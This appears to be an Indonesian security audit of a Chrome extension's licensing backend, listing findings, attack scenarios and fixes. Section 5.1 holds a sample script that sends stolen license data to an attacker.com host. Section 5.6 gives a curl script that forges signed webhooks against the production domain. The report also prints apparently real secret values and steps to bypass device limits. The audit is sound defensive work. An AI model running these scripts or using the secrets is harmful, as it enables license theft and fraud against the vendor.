# Audit Keamanan & Fungsionalitas — Sistem Lisensi Texty

**Tanggal:** 18 Mei 2026  
**Auditor:** Automated Security Audit  
**Cakupan:** `texty/app` + `texty/web` (seluruh source code, konfigurasi, dan infrastruktur)  
**Versi Kode:** `1a08b9b` (HEAD)

---

## Daftar Isi

1. [Ringkasan Eksekutif](#1-ringkasan-eksekutif)
2. [Ruang Lingkup & Asumsi Lingkungan](#2-ruang-lingkup--asumsi-lingkungan)
3. [Analisis Fungsionalitas Lisensi](#3-analisis-fungsionalitas-lisensi)
4. [Temuan Keamanan](#4-temuan-keamanan)
5. [Skenario Serangan & Eksploitasi](#5-skenario-serangan--eksploitasi)
6. [Rekomendasi Perbaikan](#6-rekomendasi-perbaikan)
7. [Lampiran: Referensi File](#7-lampiran-referensi-file)

---

## 1. Ringkasan Eksekutif

Sistem lisensi Texty menggunakan model **server-side validation** dengan HMAC-SHA256 hashing, device binding, dan rate limiting. Secara arsitektur, pendekatannya sudah benar: license key digenerate server-side, divalidasi via API, dan client menyimpan status di `chrome.storage.local`.

**Namun, terdapat 4 temuan CRITICAL dan 7 temuan HIGH yang harus diselesaikan sebelum publikasi ke Chrome Web Store.** Temuan paling serius adalah:

| # | Severity | Temuan |
|---|----------|--------|
| C1 | CRITICAL | License key plaintext tersimpan di database Supabase (`licenses.key`) — menghilangkan nilai HMAC hashing |
| C2 | CRITICAL | License key plaintext tersimpan di `chrome.storage.local` — dapat diekstrak oleh malware/ekstensi lain |
| C3 | CRITICAL | `LICENSE_HASH_SECRET` asli tercantum di `web/.env.example` (modifikasi unstaged) — risiko commit tidak sengaja |
| C4 | CRITICAL | Semua kredensial production di `web/.env.local` — Supabase service_role, LemonSqueezy secret, Resend API key |

**Kesimpulan:** Sistem dapat berfungsi, tetapi dalam kondisi saat ini **tidak aman untuk production**. Rekomendasi prioritas harus diimplementasikan sebelum publish.

---

## 2. Ruang Lingkup & Asumsi Lingkungan

### 2.1 File yang Diaudit

| Komponen | Path | Bahasa/Framework |
|----------|------|-----------------|
| Extension (app) | `texty/app/src/` | TypeScript, React 18, Plasmo 0.90.5 |
| Backend API (web) | `texty/web/src/` | TypeScript, Next.js 16, React 19 |
| Database | Supabase (`hsxnaisnepkfxnqjqkou`) | PostgreSQL |
| Build config | `texty/app/package.json`, `texty/web/package.json` | — |
| Env files | `.env`, `.env.local`, `.env.example` | — |
| Scripts | `texty/web/scripts/` | Node.js |

### 2.2 Konteks Eksekusi

| Komponen | Runtime | Akses |
|----------|---------|-------|
| `background/index.ts` | Chrome Service Worker | `chrome.storage`, `chrome.alarms`, `fetch` |
| Content scripts (`expander.ts`, `inline-search.tsx`) | Isolated world, per-tab | `chrome.storage`, DOM |
| `options.tsx` (Dashboard) | Extension page | `chrome.storage`, `fetch` |
| `popup.tsx` | Extension popup | `chrome.storage` |
| API routes (`/api/license/*`) | Vercel / Node.js server | Supabase service_role, environment variables |
| Webhook (`/api/webhooks/lemonsqueezy`) | Vercel / Node.js server | Supabase service_role, LemonSqueezy secret |

### 2.3 Dependensi Eksternal Terkait Lisensi

| Dependensi | Versi | Peran |
|-----------|-------|-------|
| `@plasmohq/storage` | ^1.15.0 | Wrapper `chrome.storage` API |
| `@supabase/supabase-js` | ^2.39.0 | Database client (server-side) |
| `resend` | ^3.2.0 | Email pengiriman license key |
| `plasmo` | 0.90.5 | Extension framework & build tool |
| Web Crypto API | Native | HMAC-SHA256, SHA-256 hashing |

### 2.4 Asumsi Keamanan Lingkungan

- **Server-side (Vercel):** Environment variables aman; tidak ada akses langsung ke filesystem production
- **Client-side (Chrome):** `chrome.storage.local` dianggap tidak aman (dapat dibaca oleh malware, ekstensi lain, atau akses fisik)
- **Transport:** HTTPS digunakan untuk semua API calls; diasumsikan tidak ada MITM pada koneksi TLS
- **Database:** Supabase service_role key hanya diketahui server; database tidak dapat diakses langsung dari client

---

## 3. Analisis Fungsionalitas Lisensi

### 3.1 Alur Lengkap

```
                    ┌────────────────────────────────────────┐
                    │         LEMONSQUEEZY WEBHOOK            │
                    │  (web/src/app/api/webhooks/lemonsqueezy)│
                    └────────────────┬───────────────────────┘
                                     │
                    ┌────────────────▼───────────────────────┐
                    │  1. Verifikasi signature webhook        │
                    │  2. Generate license key (random 16B)   │
                    │  3. Hash key dgn HMAC-SHA256            │
                    │  4. Insert ke Supabase:                 │
                    │     - licenses.key (PLAINTEXT ⚠️)       │
                    │     - licenses.key_hash (HMAC)          │
                    │  5. Kirim email via Resend              │
                    └────────────────┬───────────────────────┘
                                     │
         ┌───────────────────────────┼───────────────────────────┐
         │                           │                           │
         ▼                           ▼                           ▼
┌─────────────────┐     ┌─────────────────────┐     ┌─────────────────────┐
│   AKTIVASI       │     │    VALIDASI          │     │   DEAKTIVASI         │
│ /api/license/    │     │ /api/license/        │     │ /api/license/        │
│ activate         │     │ validate             │     │ deactivate           │
├─────────────────┤     ├─────────────────────┤     ├─────────────────────┤
│ Input: key +     │     │ Input: key +         │     │ Input: key +         │
│   deviceId       │     │   deviceId           │     │   deviceId           │
│                  │     │                      │     │                      │
│ 1. Rate limit    │     │ 1. Rate limit        │     │ 1. Rate limit        │
│ 2. Hash key →    │     │ 2. Hash key →        │     │ 2. Lookup by         │
│    lookup by hash│     │    lookup by hash    │     │    plaintext key ⚠️  │
│ 3. Fallback:     │     │ 3. Fallback:         │     │ 3. Hash deviceId     │
│    plaintext key │     │    plaintext key     │     │ 4. Verify device     │
│ 4. Check:        │     │ 4. Check lockout     │     │    registered        │
│    - lockout     │     │ 5. Check:            │     │ 5. Remove device     │
│    - status      │     │    - status          │     │    activation        │
│    - expiry      │     │    - expiry          │     │ 6. Audit log         │
│ 5. Hash deviceId │     │ 6. Hash deviceId     │     │                      │
│ 6. Check device  │     │ 7. Verify device     │     │                      │
│    limit (3/5)   │     │    registered        │     │                      │
│ 7. Register dev. │     │ 8. Update timestamps │     │                      │
│ 8. Return tier   │     │ 9. Return tier       │     │                      │
└─────────────────┘     └─────────────────────┘     └─────────────────────┘
         │                           │                           │
         └───────────────────────────┼───────────────────────────┘
                                     │
                    ┌────────────────▼───────────────────────┐
                    │        CLIENT (app/src/services/)       │
                    │                                         │
                    │  license.ts:                            │
                    │  • getLicense() → chrome.storage.local  │
                    │  • activate()  → POST /api/license/...  │
                    │  • validate()  → POST /api/license/...  │
                    │  • deactivate()→ POST + optimistic      │
                    │                                         │
                    │  background/index.ts:                   │
                    │  • chrome.alarms (7 hari) → validate()  │
                    │  • chrome.runtime.onStartup → validate()│
                    │  • chrome.runtime.onInstalled →         │
                    │      clear storage + open onboarding    │
                    │                                         │
                    │  storage: chrome.storage.local          │
                    │  keys: texty_license (PLAINTEXT ⚠️)     │
                    └─────────────────────────────────────────┘
```

### 3.2 Kode Kunci per Fungsi

| Fungsi | File | Baris |
|--------|------|-------|
| **Generate key** (random 16B → base32 → TXTY-XXXX-XXXX-XXXX-XXXX) | `web/src/lib/license.ts` | 5-50 |
| **Hash key** (HMAC-SHA256, server-side secret) | `web/src/lib/license.ts` | 56-87 |
| **Hash device ID** (SHA-256) | `web/src/lib/license.ts` | 112-137 |
| **Aktivasi** (lookup + device registration + limit check) | `web/src/app/api/license/activate/route.ts` | 17-201 |
| **Validasi** (lookup + device verification) | `web/src/app/api/license/validate/route.ts` | 17-166 |
| **Deaktivasi** (lookup + device removal + audit log) | `web/src/app/api/license/deactivate/route.ts` | 17-136 |
| **Rate limiting** (Upstash Redis + in-memory fallback) | `web/src/lib/rate-limit.ts` | 46-102 |
| **Webhook handler** (LemonSqueezy → license generation) | `web/src/app/api/webhooks/lemonsqueezy/route.ts` | 29-373 |
| **Client activate** (fetch + store) | `app/src/services/license.ts` | 92-126 |
| **Client validate** (fetch + cache + grace period) | `app/src/services/license.ts` | 131-222 |
| **Client deactivate** (optimistic clear + fire-and-forget) | `app/src/services/license.ts` | 227-253 |
| **Periodic validation** (chrome.alarms setiap 7 hari) | `app/src/background/index.ts` | 7-9, 66-81 |
| **Clean install handler** (clear storage on fresh install) | `app/src/background/index.ts` | 27-31 |

---

## 4. Temuan Keamanan

### 4.1 Severity: CRITICAL

---

#### [C1] License Key Plaintext di Database Supabase

**File:** `web/src/app/api/webhooks/lemonsqueezy/route.ts:130-131`  
**Deskripsi:** Webhook menyimpan license key dalam bentuk plaintext di kolom `licenses.key`, meskipun `licenses.key_hash` (HMAC-SHA256) juga ada. Ini menghilangkan tujuan hashing — siapa pun dengan akses database dapat melihat semua license key.

```typescript
// web/src/app/api/webhooks/lemonsqueezy/route.ts:129-134
const { data: license, error: licenseError } = await supabase
  .from('licenses')
  .insert({
    user_id: user.id,
    key: licenseKey,        // ⚠️ PLAINTEXT — tidak diperlukan!
    key_hash: keyHash,      // ✅ HMAC hash — cukup untuk lookup
    ...
  })
```

**Dampak:**
- Database compromise = semua license key bocor
- Tidak ada perlindungan terhadap insider threat (admin DB bisa melihat semua key)
- Lookup plaintext di endpoint `activate` dan `validate` (fallback) serta `deactivate` (satu-satunya metode) membuat hashing tidak berguna

---

#### [C2] License Key Plaintext di chrome.storage.local

**File:** `app/src/services/license.ts:28, 116-125`  
**Deskripsi:** License key disimpan dalam bentuk plaintext di `chrome.storage.local`. Storage ini dapat dibaca oleh:
- Malware dengan akses filesystem
- Ekstensi Chrome lain (jika ada exploit)
- Siapa pun dengan akses fisik ke mesin
- Script injeksi pada halaman ekstensi

```typescript
// app/src/services/license.ts:116-125
const license: License = {
  tier: data.tier as LicenseTier,
  licenseKey: key,          // ⚠️ PLAINTEXT disimpan
  email: data.email as string,
  activatedAt: Date.now(),
  lastValidatedAt: Date.now()
}
await setLicense(license)   // → chrome.storage.local
```

**Dampak:**
- Key dapat dicuri dan digunakan di device lain (jika di bawah limit device)
- Tidak ada mekanisme untuk mendeteksi key yang dicuri dari storage

---

#### [C3] LICENSE_HASH_SECRET Tercantum di .env.example (Unstaged)

**File:** `web/.env.example:17` (working tree, modified)  
**Deskripsi:** File `web/.env.example` di working tree saat ini mengandung nilai asli `LICENSE_HASH_SECRET`:
```
LICENSE_HASH_SECRET=b13eb67a307e8e1688bcb29196ad309c8cfbfcf1c4c9c20ca373959750a63e1a
```

Meskipun `.env.example` tidak di-track oleh git untuk web (karena rule `.env*`), file ini ada di working tree dan berisiko:
- Commit tidak sengaja jika seseorang menghapus rule `.env*` dari `.gitignore`
- File system backup / sync tools dapat mengekspos file ini
- Developer baru yang clone repo akan melihat secret asli jika file ini tidak sengaja tercommit

**Dampak:** Jika secret ini bocor, attacker dapat:
- Membuat HMAC hash sendiri untuk license key palsu
- Memverifikasi apakah sebuah string adalah license key valid (dengan membandingkan hash)
- Lookup database menjadi tidak perlu — attacker bisa brute-force key format TXTY-*

---

#### [C4] Kredensial Production di .env.local

**File:** `web/.env.local` (tidak di-track, tapi ada di filesystem)  
**Deskripsi:** File ini mengandung semua kredensial production:
```
SUPABASE_SERVICE_ROLE_KEY=eyJh...   ← Full DB access
LEMONSQUEEZY_WEBHOOK_SECRET=3f1a...  ← Bisa memalsukan webhook
RESEND_API_KEY=re_enfX...            ← Bisa mengirim email palsu
UPSTASH_REDIS_REST_TOKEN=gQAA...     ← Bisa memanipulasi rate limit
```

Meskipun di-gitignore (`.env*.local`), file ini tetap ada di filesystem developer. **Risiko**: malware, backup tools, atau screen sharing dapat mengekspos file ini.

**Dampak:** Full compromise seluruh sistem — database, payment gateway, email, dan rate limiting.

---

### 4.2 Severity: HIGH

---

#### [H1] Tidak Ada Autentikasi pada Endpoint Lisensi

**File:** `web/src/app/api/license/activate/route.ts`, `validate/route.ts`, `deactivate/route.ts`  
**Deskripsi:** Ketiga endpoint API tidak memerlukan autentikasi apapun. Siapa pun yang mengetahui URL dapat memanggilnya. Pertahanan hanya berupa:
- Rate limiting (IP + key-based)
- Format key yang valid (TXTY-XXXX-XXXX-XXXX-XXXX)

```typescript
// Tidak ada authentication header, API key, atau session check
export async function POST(request: NextRequest) {
  const body = await request.json()
  const { key, deviceId } = body  // ← Siapa pun bisa kirim ini
  ...
}
```

**Dampak:**
- Attacker dapat melakukan brute-force key secara terdistribusi (setiap IP dapat 30 req/menit)
- Rate limiting IP-based mudah dibypass dengan proxy/VPN
- Endpoint dapat di-DDoS tanpa konsekuensi selain rate limit

---

#### [H2] Deactivate Hanya Lookup Plaintext Key

**File:** `web/src/app/api/license/deactivate/route.ts:66-70`  
**Deskripsi:** Tidak seperti `activate` dan `validate` yang mencoba `key_hash` dulu lalu fallback ke plaintext, endpoint `deactivate` **hanya** mencari via plaintext key:

```typescript
// deactivate/route.ts:66-70
const { data: license, error: licenseError } = await supabase
  .from('licenses')
  .select('id')
  .eq('key', key)       // ⚠️ Hanya plaintext lookup
  .single()
```

**Dampak:**
- Jika di masa depan plaintext key dihapus dari database, deactivate akan selalu gagal
- Inkonsistensi dengan endpoint lain — memperumit pemeliharaan

---

#### [H3] Device ID Dapat Diregenerasi

**File:** `app/src/services/license.ts:41-60`, `app/src/background/index.ts:29-30`  
**Deskripsi:** Device ID digenerate dari `crypto.randomUUID()` dan disimpan di `chrome.storage.local`. Jika user (atau malware) menghapus key `texty_device_uuid` dari storage, ID baru akan digenerate. Ini memungkinkan:

1. Hapus `texty_device_uuid` → dapatkan device ID baru
2. Hapus `texty_license` → dapatkan license key baru (jika tahu key-nya)
3. Aktifkan di "device baru" — melewati limit device

```typescript
// license.ts:41-45
export const getDeviceId = async (): Promise<string> => {
  let uuid = await storage.get<string>(DEVICE_UUID_KEY)
  if (!uuid) {
    uuid = crypto.randomUUID()  // ← Regenerasi jika dihapus
    await storage.set(DEVICE_UUID_KEY, uuid)
  }
```

Selain itu, `background/index.ts` sekarang menghapus `texty_device_uuid` pada fresh install — ini benar, tapi berarti setelah uninstall → install ulang, user mendapat device ID baru dan bisa melewati limit device.

**Dampak:** User dapat menggunakan 1 license key di >3 device dengan cara menghapus storage.

---

#### [H4] Grace Period 30 Hari untuk Lisensi Ditolak

**File:** `app/src/services/license.ts:166-196`  
**Deskripsi:** Jika server merespon `valid: false`, client memiliki grace period 30 hari sebelum benar-benar kembali ke tier free:

```typescript
// license.ts:166-196
if (!data.valid) {
  const daysSinceValidation = license.lastValidatedAt 
    ? (Date.now() - license.lastValidatedAt) / (1000 * 60 * 60 * 24)
    : 999
  
  if (daysSinceValidation > 30) {
    // Baru setelah 30 hari → free tier
    const freeLicense: License = { tier: "free" }
    await setLicense(freeLicense)
    return freeLicense
  }
  
  // Masih dalam grace period → kembalikan license cached
  return license
}
```

**Dampak:**
- Lisensi yang direfund/dibatalkan masih bisa digunakan hingga 30 hari
- Validasi hanya terjadi setiap 7 hari (via `chrome.alarms`) — jadi bisa lebih dari 30 hari dalam praktiknya
- Attacker yang key-nya terdeteksi dan dinonaktifkan tetap bisa pakai berminggu-minggu

---

#### [H5] API Base URL Hardcoded di Build Time

**File:** `app/.env`, `app/src/services/license.ts:20`  
**Deskripsi:** URL API (`https://texty.algorhytme.site`) di-hardcode di `.env` dan di-build ke dalam ekstensi. Tidak ada mekanisme untuk mengubah URL tanpa rebuild dan republish ekstensi.

```typescript
// license.ts:20
export const API_BASE = process.env.PLASMO_PUBLIC_API_BASE || "https://texty.algorhytme.site"
```

**Dampak:**
- Jika domain expire atau di-hijack, semua instalasi ekstensi menjadi tidak berfungsi
- Tidak ada fallback URL
- Roadmap: ekstensi yang sudah terlanjur terbit tidak bisa di-update URL-nya secara remote

---

#### [H6] CSP Potensial Longgar untuk Extension Pages

**File:** `app/package.json:60-62`  
**Deskripsi:** Content Security Policy saat ini:
```json
"extension_pages": "default-src 'self'; script-src 'self'; object-src 'none'; 
style-src 'self' 'unsafe-inline'; font-src 'self' data:; 
img-src 'self' data: blob:; connect-src 'self' https://texty.algorhytme.site"
```

Tidak ada `'unsafe-inline'` untuk script (✅ baik), tetapi `style-src 'unsafe-inline'` diperlukan untuk Tailwind CSS runtime. `connect-src` dibatasi dengan baik ke domain API saja.

**Risiko:** Jika ada XSS di halaman ekstensi (options, popup, onboarding), attacker dapat:
- Fetch ke `texty.algorhytme.site` melalui `connect-src` (tapi API endpoint sudah rate-limited)
- Tidak bisa exfiltrate data ke external domain (✅)

---

#### [H7] Tidak Ada Perlindungan Terhadap Reverse Engineering

**File:** Seluruh `app/src/`  
**Deskripsi:** Kode ekstensi Chrome dapat dengan mudah diinspeksi:
1. Buka `chrome://extensions` → aktifkan Developer mode
2. Klik "Inspect views: background page" pada ekstensi
3. Source code lengkap tersedia di tab Sources

```javascript
// Attacker bisa membaca ini dari DevTools:
export const API_BASE = "https://texty.algorhytme.site"
export const activate = async (key, deviceId) => { ... }
export const validate = async () => { ... }
```

**Dampak:**
- Attacker memahami seluruh flow validasi
- Rate limit thresholds (30 req/menit/IP, 10 req/menit/key) terlihat
- Attacker bisa membuat klien kustom yang mensimulasikan ekstensi
- Format device ID (SHA-256 dari `extensionId:uuid`) diketahui

---

### 4.3 Severity: MEDIUM

---

#### [M1] Rate Limiting Fallback In-Memory Tidak Terdistribusi

**File:** `web/src/lib/rate-limit.ts:88-102`  
**Deskripsi:** Jika Upstash Redis tidak tersedia, rate limiter fallback ke in-memory `Map`. Di environment serverless (Vercel), setiap function instance memiliki Map sendiri — rate limit bisa di-reset dengan memicu cold start baru.

**Dampak:** Dalam kondisi fallback (Redis down), attacker bisa melewati rate limit dengan memicu banyak cold start.

---

#### [M2] Supabase Client Menggunakan Service Role Tanpa Batasan

**File:** `web/src/lib/supabase/server.ts:3-18`  
**Deskripsi:** Semua query database menggunakan service_role key yang melewati Row Level Security. Karena RLS di-enable tanpa policy di semua tabel, ini adalah satu-satunya cara query berfungsi — tapi berarti **setiap kode server-side** yang menggunakan client ini memiliki akses penuh ke database.

```typescript
// server.ts:13
return createClient(supabaseUrl, supabaseServiceRoleKey, { ... })
```

**Dampak:** Jika ada bug di salah satu endpoint yang menyebabkan SQL injection (sulit dengan Supabase SDK, tapi mungkin), attacker mendapat full DB access.

---

#### [M3] Tidak Ada API Versioning

**File:** `web/src/app/api/license/*/route.ts`  
**Deskripsi:** Endpoint API tidak memiliki versioning (`/api/v1/license/...`). Setiap perubahan format request/response akan langsung memengaruhi semua client.

**Dampak:** Tidak bisa deploy breaking changes tanpa memaksa semua user upgrade ekstensi.

---

#### [M4] Validasi Key Tidak Memeriksa Panjang/Format sebelum Hash

**File:** `web/src/app/api/license/activate/route.ts:29-37`  
**Deskripsi:** Input key hanya diperiksa apakah ada (`!key`) tapi tidak divalidasi formatnya (harus `TXTY-XXXX-XXXX-XXXX-XXXX`). String sangat panjang bisa dikirim untuk mencoba DoS via HMAC computation.

```typescript
if (!key || !deviceId) {
  return NextResponse.json({ valid: false, reason: 'INVALID_KEY' }, { status: 400 })
}
// ⚠️ Tidak ada validasi format key
```

**Dampak:** Potensi resource exhaustion dengan key yang sangat panjang (HMAC-SHA256 on very long input).

---

#### [M5] fetchWithTimeout Tidak Mencegah Slow Read

**File:** `app/src/services/license.ts:65-87`  
**Deskripsi:** `AbortController` hanya membatalkan request yang terlalu lama untuk **memulai**. Jika server merespon headers dengan cepat tapi mengirim body sangat lambat (slow read), timeout tidak akan terpicu karena `fetch` sudah resolve.

**Dampak:** Attacker dengan kontrol atas server (atau MITM) bisa melakukan slow read attack.

---

### 4.4 Severity: LOW

---

#### [L1] Error Messages Sedikit Tidak Seragam

**Deskripsi:** Beberapa endpoint mengembalikan `SERVER_ERROR` (500) sementara yang lain `DATABASE_ERROR`. Perbedaan ini bisa digunakan untuk fingerprinting.

Aktivasi:
```typescript
// 500 → DATABASE_ERROR
{ valid: false, reason: 'DATABASE_ERROR' }
// catch-all → SERVER_ERROR
{ valid: false, reason: 'SERVER_ERROR' }
```

Validasi:
```typescript
// catch-all → SERVER_ERROR (tanpa DATABASE_ERROR yang eksplisit)
```

---

#### [L2] Tidak Ada Content-Type Validation

**Deskripsi:** Endpoint API menerima request body apapun tanpa memvalidasi `Content-Type: application/json`. Request dengan body non-JSON akan gagal di `request.json()` dengan error 500 generik.

---

#### [L3] fetchWithTimeout Tidak Dikonfigurasi per Endpoint

**Deskripsi:** Semua pemanggilan `fetchWithTimeout` menggunakan default 8000ms yang sama. Endpoint berbeda mungkin memerlukan timeout berbeda (aktivasi mungkin lebih lambat dari validasi karena insert device).

---

## 5. Skenario Serangan & Eksploitasi

### 5.1 Pencurian License Key dari Storage

**Severity:** CRITICAL | **Temuan:** C2

**Langkah reproduksi:**
1. Install ekstensi Texty dan aktivasi dengan license key valid
2. Buka DevTools → Application → Storage → Chrome Storage → `chrome-extension://[id]`
3. Cari key `texty_license` → value berisi license key plaintext:
   ```json
   {"tier":"lifetime","licenseKey":"TXTY-TEST-TEST-TEST","email":"..."}
   ```
4. Gunakan key tersebut di device lain untuk aktivasi

**Atau via malware:**
```javascript
// Script injeksi di halaman ekstensi
chrome.storage.local.get("texty_license", (result) => {
  fetch("https://attacker.com/steal", {
    method: "POST",
    body: JSON.stringify(result.texty_license)
  })
})
```

---

### 5.2 Bypass Device Limit dengan Menghapus Storage

**Severity:** HIGH | **Temuan:** H3

**Langkah reproduksi:**
1. Aktifkan license key di 3 device (limit lifetime)
2. Di device ke-4: buka DevTools → hapus `texty_device_uuid` dan `texty_license`
3. Tutup dan buka ulang ekstensi → onboarding akan muncul (karena `onInstalled` clear)
4. Lewati onboarding → buka Settings → masukkan key yang sama → aktivasi berhasil
5. Device ke-4 sekarang terdaftar

**Mengapa bisa terjadi:**
- `getDeviceId()` mengenerate UUID baru jika storage dihapus (line 43-45 license.ts)
- `onInstalled` clean install menghapus seluruh storage — user mendapatkan device ID baru yang bersih
- Server tidak bisa membedakan "device baru genuine" dengan "device baru karena storage dihapus"
- Tidak ada hardware fingerprinting (fingerprint, userAgent, screen resolution)

---

### 5.3 Eksploitasi Grace Period 30 Hari

**Severity:** HIGH | **Temuan:** H4

**Langkah reproduksi:**
1. User membeli lisensi → refund
2. Webhook `order_refunded` diproses → lisensi status menjadi `refunded`
3. Validasi klien berikutnya (7 hari kemudian via alarm) → server mengembalikan `valid: false`
4. Klien masuk grace period → tetap berfungsi dengan semua fitur pro
5. Ini bertahan hingga 30 hari + 7 hari (interval validasi) = ~37 hari sebelum benar-benar kembali ke free

**Kalkulasi maksimum:**
- Validasi terjadi setiap 7 hari (chrome.alarms periodInMinutes: 7 × 24 × 60)
- Grace period: 30 hari
- Jika refund terjadi tepat setelah validasi: 30 + 7 = 37 hari
- Jika user mengakses `options.tsx` dan melakukan Force Validate: validasi langsung terpicu, tapi tetap masuk grace period

---

### 5.4 Brute Force License Key

**Severity:** HIGH | **Temuan:** H1

**Analisis keyspace:**
- Format: `TXTY-XXXX-XXXX-XXXX-XXXX`
- 16 karakter base32 (A-Z, 2-7) = 32^16 = 1.2 × 10^24 kemungkinan
- Rate limit: 30 req/menit/IP, 10 req/menit/key
- Untuk brute force lengkap dengan 1 IP: tidak praktis
- **Tapi:** jika attacker memiliki daftar email user yang legitimate (dari data breach), mereka bisa mencoba key yang bocor

**Serangan yang lebih realistis:**
- Attacker mendapat akses ke `web/.env.local` → tahu `LICENSE_HASH_SECRET`
- Attacker mendapat akses ke database → tahu format key dan bisa membaca `key_hash`
- Tapi dengan secret, attacker bisa men-generate key palsu:
  ```javascript
  // Attacker dengan LICENSE_HASH_SECRET
  const key = generateLicenseKey()  // dari source code
  const hash = hashLicenseKey(key)  // pakai secret yang dicuri
  // Insert langsung ke DB dengan hash ini
  ```

---

### 5.5 Replay Attack pada Aktivas/Validasi

**Severity:** MEDIUM | **Temuan:** — (tidak ada nonce/timestamp di request)

**Langkah reproduksi:**
1. Capture request aktivasi dengan proxy (HTTPS harus di-bypass dulu)
2. Replay request yang sama dari IP berbeda
3. Karena tidak ada nonce/timestamp di body request, server tidak bisa membedakan request asli dan replay
4. Rate limiting per-IP membantu, tapi tidak mencegah replay dari IP berbeda

**Request body:**
```json
{
  "key": "TXTY-AAAA-BBBB-CCCC-DDDD",
  "deviceId": "AbCdEf1234567890"
}
```
Tidak ada `nonce`, `timestamp`, atau `signature` — body ini sepenuhnya replayable.

---

### 5.6 Pemalsuan Webhook LemonSqueezy (Jika Secret Bocor)

**Severity:** CRITICAL (jika secret bocor) | **Temuan:** C4

Jika `LEMONSQUEEZY_WEBHOOK_SECRET` bocor (dari `.env.local`), attacker dapat:
1. Men-generate license key sendiri (kode `generateLicenseKey()` publik)
2. Memanggil webhook endpoint dengan payload `order_created` palsu
3. Menandatangani dengan secret yang bocor
4. Database akan mencatat license key baru sebagai valid

```bash
# Attacker script
SECRET="3f1ad5b94efb7569b678e1b08d0b87990ab3d960"
PAYLOAD='{"meta":{"event_name":"order_created"},"data":{"attributes":{"user_email":"attacker@evil.com","identifier":"fake-1"}}}'
SIGNATURE=$(echo -n "$PAYLOAD" | openssl dgst -sha256 -hmac "$SECRET" | cut -d' ' -f2)

curl -X POST https://texty.algorhytme.site/api/webhooks/lemonsqueezy \
  -H "Content-Type: application/json" \
  -H "X-Signature: $SIGNATURE" \
  -d "$PAYLOAD"
# → License key baru terbuat dan dikirim ke email attacker!
```

---

## 6. Rekomendasi Perbaikan

### 6.1 Prioritas CRITICAL — Harus Diselesaikan Sebelum Publish

#### [R1] Hapus Plaintext Key dari Database
**File:** `web/src/app/api/webhooks/lemonsqueezy/route.ts`, database schema  
**Tindakan:**
1. Hapus kolom `licenses.key` dari database (setelah migrasi data ke `key_hash`)
2. Ubah semua lookup untuk menggunakan `key_hash` secara eksklusif
3. Hapus fallback plaintext di endpoint `activate` dan `validate`

```sql
-- Migrasi: pastikan semua row memiliki key_hash
UPDATE licenses SET key_hash = encode(hmac(key, '...', 'sha256'), 'hex') WHERE key_hash IS NULL;

-- Setelah verifikasi, hapus kolom
ALTER TABLE licenses DROP COLUMN key;
```

```typescript
// Perbaikan activate/validate: hanya key_hash lookup
const keyHash = await hashLicenseKey(key)
const result = await supabase
  .from('licenses')
  .select('*')
  .eq('key_hash', keyHash)
  .single()
// Hapus fallback ke .eq('key', key)
```

---

#### [R2] Jangan Simpan License Key Plaintext di Client

**File:** `app/src/services/license.ts`  
**Tindakan:** Alih-alih menyimpan `licenseKey` di storage, simpan hanya `key_prefix` (4 karakter pertama) untuk display. Gunakan `key_hash` untuk komunikasi dengan server. **Tapi hati-hati** — ini perubahan arsitektur besar karena server saat ini expect plaintext key.

**Opsi A (rekomendasi jangka panjang):** Token-based authentication
1. Aktivasi: klien kirim `key` + `deviceId` → server validasi → server return `session_token` (JWT signed dengan secret server)
2. Klien simpan `session_token` (bukan key)
3. Validasi: klien kirim `session_token` → server verifikasi signature JWT
4. Session token memiliki expiry (mis. 7 hari) — menghilangkan need untuk grace period

**Opsi B (minimal change):** Encrypt key dengan device-specific key
```typescript
// Enkripsi sebelum simpan
const deviceKey = await deriveDeviceKey()  // dari device UUID
const encryptedKey = await encrypt(key, deviceKey)
await storage.set(LICENSE_KEY, { tier, encryptedKey, ... })
```

---

#### [R3] Hapus Secret dari .env.example

**File:** `web/.env.example`  
**Tindakan:**
1. Ganti `LICENSE_HASH_SECRET=b13eb6...` dengan `LICENSE_HASH_SECRET=`
2. Rotate secret di production (generate baru)
3. Update `.env.local` dengan secret baru
4. Verifikasi bahwa `.env.example` bersih dengan `git diff`

```bash
# Rotasi secret
node -e "console.log(require('crypto').randomBytes(32).toString('hex'))"
# → update LICENSE_HASH_SECRET di .env.local dengan nilai baru
# → re-hash semua license key di database dengan secret baru
```

---

#### [R4] Amankan .env.local

**Tindakan:**
1. Pastikan `.env.local` tidak pernah di-commit (sudah di-gitignore ✅)
2. Tambahkan `.env.local` ke `.gitignore` root untuk defense-in-depth
3. Pertimbangkan menggunakan `.env vault` atau secrets manager untuk team development
4. Untuk Vercel production: set environment variables melalui dashboard Vercel, bukan file

---

### 6.2 Prioritas HIGH — Selesaikan Sebelum/Segera Setelah Publish

#### [R5] Tambahkan Autentikasi pada API Endpoint

**File:** Semua `web/src/app/api/license/*/route.ts`  
**Tindakan:** Tambahkan shared secret (API key) yang dikirim via header:

```typescript
// Middleware autentikasi
const API_SECRET = process.env.LICENSE_API_SECRET

function authenticate(request: NextRequest): boolean {
  const authHeader = request.headers.get('authorization')
  if (!authHeader || !authHeader.startsWith('Bearer ')) return false
  // Gunakan timingSafeEqual untuk mencegah timing attack
  const token = authHeader.slice(7)
  return timingSafeEqual(
    Buffer.from(token),
    Buffer.from(API_SECRET || '')
  )
}

// Di setiap endpoint:
if (!authenticate(request)) {
  return NextResponse.json({ error: 'Unauthorized' }, { status: 401 })
}
```

**Catatan:** Secret ini akan di-build ke dalam ekstensi, jadi masih bisa diekstrak via reverse engineering. Tapi ini menaikkan barrier secara signifikan — attacker harus reverse-engineer ekstensi dulu sebelum bisa memanggil API.

---

#### [R6] Perbaiki Deactivate untuk Gunakan key_hash

**File:** `web/src/app/api/license/deactivate/route.ts:66-70`  
**Tindakan:** Tambahkan HMAC lookup seperti endpoint lain:

```typescript
// Tambahkan key_hash lookup
const keyHash = await hashLicenseKey(key).catch(() => null)
let license = null

if (keyHash) {
  const result = await supabase
    .from('licenses')
    .select('id')
    .eq('key_hash', keyHash)
    .single()
  license = result.data
}

// Fallback ke plaintext hanya jika key_hash gagal
if (!license) {
  const result = await supabase
    .from('licenses')
    .select('id')
    .eq('key', key)
    .single()
  license = result.data
}
```

---

#### [R7] Perkuat Device Binding

**File:** `app/src/services/license.ts:41-60`  
**Tindakan:** Device ID saat ini terlalu mudah direset. Opsi perbaikan:

1. **Simpan multiple entropy sources** — gabungkan `chrome.runtime.id`, timestamp instalasi, dan random UUID sehingga menghapus satu storage key tidak cukup
2. **Gunakan `chrome.storage.session`** (MV3) untuk menyimpan device ID — tidak bisa diakses oleh ekstensi lain
